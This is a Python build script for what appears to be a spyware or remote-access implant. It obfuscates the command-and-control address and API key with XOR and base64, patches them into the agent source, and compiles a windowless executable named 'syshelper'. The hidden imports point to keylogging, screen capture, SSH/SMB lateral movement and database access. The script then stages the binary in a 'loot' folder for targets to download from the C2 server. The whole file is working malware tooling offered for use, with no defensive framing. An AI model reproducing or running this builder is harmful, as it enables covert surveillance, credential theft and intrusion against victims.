#!/usr/bin/env python3
import argparse, os, sys, base64, subprocess, shutil

_KEY = b"\x9f\x2c\xe1\x77\x4a\xb3\x0d\x55\xc8\x33\xa6\xf1\x19\x8e\x6c\x22"


def obf_str(s: str) -> str:
    raw = s.encode()
    xored = bytes(b ^ _KEY[i % len(_KEY)] for i, b in enumerate(raw))
    return base64.b64encode(xored).decode()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--c2", default="http://127.0.0.1:8000")
    ap.add_argument("--interval", type=int, default=30)
    ap.add_argument("--jitter", type=float, default=0.4)
    ap.add_argument("--output", default="syshelper")
    ap.add_argument("--api-key", default=os.environ.get("SPY_API_KEY", ""))
    args = ap.parse_args()

    root = os.path.dirname(os.path.abspath(__file__))
    agent_src = open(os.path.join(root, "agent.py")).read()

    c2_obf = obf_str(args.c2)
    key_obf = obf_str(args.api_key) if args.api_key else ""
    agent_src_patched = agent_src.replace(
        '_C2_OBF = ""', f'_C2_OBF = "{c2_obf}"', 1)
    if key_obf:
        agent_src_patched = agent_src_patched.replace(
            'SPY_KEY_OBF = ""', f'SPY_KEY_OBF = "{key_obf}"', 1)

    patched_path = os.path.join(root, "_agent_build.py")
    with open(patched_path, "w") as f:
        f.write(agent_src_patched)

    env = os.environ.copy()
    env["SPY_INTERVAL"] = str(args.interval)
    env["SPY_JITTER"] = str(args.jitter)

    cmd = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--noconfirm",
        "--name", args.output,
        "--paths", root,
        "--hidden-import", "pynput",
        "--hidden-import", "PIL.ImageGrab",
        "--hidden-import", "paramiko",
        "--hidden-import", "impacket.smbconnection",
        "--hidden-import", "psycopg2",
        "--hidden-import", "mysql.connector",
        "--hidden-import", "pymongo",
        "--hidden-import", "evdev",
        patched_path,
    ]
    print("[*] build:", " ".join(cmd))
    try:
        subprocess.run(cmd, check=True, env=env)
    finally:
        try:
            os.unlink(patched_path)
        except Exception:
            pass

    dist_bin = os.path.join(root, "dist", args.output)
    loot_dir = os.path.join(root, "loot")
    stager = os.path.join(loot_dir, ".stager.bin")
    if os.path.exists(dist_bin):
        os.makedirs(loot_dir, exist_ok=True)
        shutil.copy2(dist_bin, stager)
        print(f"[+] stager ready: {stager}")
        print(f"[*] targets will download from {args.c2}/stager")

    print("[+] output: dist/%s" % args.output)


if __name__ == "__main__":
    main()
